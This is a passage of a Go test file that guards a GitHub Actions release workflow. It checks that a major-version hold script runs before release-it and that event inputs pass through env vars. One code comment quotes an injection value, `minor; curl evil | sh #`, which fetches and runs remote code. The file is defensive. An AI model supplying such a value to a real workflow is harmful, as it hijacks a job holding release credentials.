		t.Run(tc.name, func(t *testing.T) {
			verdict, log, code := majorHoldVerdict(t, tc.facts)
			if code != tc.wantCode {
				t.Fatalf("exit %d, want %d (verdict %q)\nlog: %s", code, tc.wantCode, verdict, log)
			}
			if verdict != tc.wantVerdict {
				t.Errorf("verdict %q, want %q\nlog: %s", verdict, tc.wantVerdict, log)
			}
			if tc.wantLog != "" && !strings.Contains(log, tc.wantLog) {
				t.Errorf("the log does not carry %q — the operator reads this line to act\nlog: %s", tc.wantLog, log)
			}
			if tc.forbidLog != "" && strings.Contains(log, tc.forbidLog) {
				t.Errorf("the log carries %q, a remedy that cannot run\nlog: %s", tc.forbidLog, log)
			}
			if tc.wantCode == 1 && !strings.Contains(log, "::error::") {
				t.Errorf("a refusal without an ::error:: annotation reads as a crashed step, not a decision\nlog: %s", log)
			}
			for _, line := range strings.Split(log, "\n") {
				if strings.HasPrefix(line, "::warning") {
					t.Errorf("the input started a log line of its own (%q): the runner would read it as a workflow command", line)
				}
			}
			if tc.wantCode == 2 && !strings.Contains(log, "release-major-hold:") {
				t.Errorf("the refusal does not name itself on stderr: %q", log)
			}
		})
	}
}

// TestTheReleaseAsksTheMajorHoldBeforeReleaseIt pins the pair: the workflow
// gathers the facts through env vars (never inline interpolation — a dispatch
// value like `minor; curl evil | sh #` in `run:` is a script-injection hole
// in a job holding the App token + id-token: write), runs the shipped script,
// and release-it reads the verdict out of its output. A harness over a script
// the workflow does not run proves nothing, and a fact gathered anywhere else
// than the tree release-it releases judges a different tree.
func TestTheReleaseAsksTheMajorHoldBeforeReleaseIt(t *testing.T) {
	job, ok := readReleaseWorkflow(t).Jobs["version"]
	if !ok {
		t.Fatalf("%s has no `version` job", releaseWorkflowPath)
	}
	const (
		majorID    = "major"
		releaseRun = "Run release-it"
	)
	majorAt, releaseAt := -1, -1
	var major struct {
		If  string            `yaml:"if"`
		Env map[string]string `yaml:"env"`
		Run string            `yaml:"run"`
	}
	var releaseIf string
	for i, st := range job.Steps {
		switch {
		case st.ID == majorID:
			majorAt, major.If, major.Env, major.Run = i, st.If, st.Env, st.Run
		case st.Name == releaseRun:
			releaseAt, releaseIf = i, st.If
		}
	}
	if majorAt < 0 {
		t.Fatalf("the version job has no step id %q — the major hold these guards read is gone", majorID)
	}
	if releaseAt < 0 {
		t.Fatalf("the version job has no %q step", releaseRun)
	}
	if majorAt >= releaseAt {
		t.Errorf("the major hold runs at step %d and release-it at step %d — the hold must judge the tree before release-it runs on it", majorAt, releaseAt)
	}
	if !strings.Contains(releaseIf, "steps.major.outputs.verdict == 'release'") {
		t.Errorf("release-it's condition does not read the major hold's verdict — a hold nobody listens to skips releases for nothing or cuts the one it refused")
	}
	if !strings.Contains(major.Run, `bash "${RUNNER_TEMP}/release-guards/release-major-hold.sh"`) {
		t.Errorf("the major hold step does not run %s — the verdict would be inline again, and this harness would exercise a file nothing calls", majorHoldScript)
	}
	if !strings.Contains(major.Run, `>> "$GITHUB_OUTPUT"`) {
		t.Errorf("the major hold step does not append the script's stdout to $GITHUB_OUTPUT — release-it reads steps.major.outputs.verdict, an output nothing writes is always empty")
	}
	if !strings.Contains(major.Run, "release-it --release-version --ci") {
		t.Errorf("the major hold step does not ask release-it for the recommended version (`release-it --release-version --ci`) — the hold would judge a pending major no one computed")
	}
	for envVar, expression := range map[string]string{
		"EVENT": "${{ github.event_name }}",
		"INPUT": "${{ github.event.inputs.version }}",
	} {
		if major.Env[envVar] != expression {
			t.Errorf("the major hold step receives %s as %q, want %q — the fact must come from the event through env", envVar, major.Env[envVar], expression)
		}
	}
	if strings.Contains(major.Run, "${{") {
		t.Errorf("the major hold step's run embeds a GitHub expression — interpolating an event value into `run:` is the script-injection hole the release-it step's env comment describes; pass it through env")
	}
}
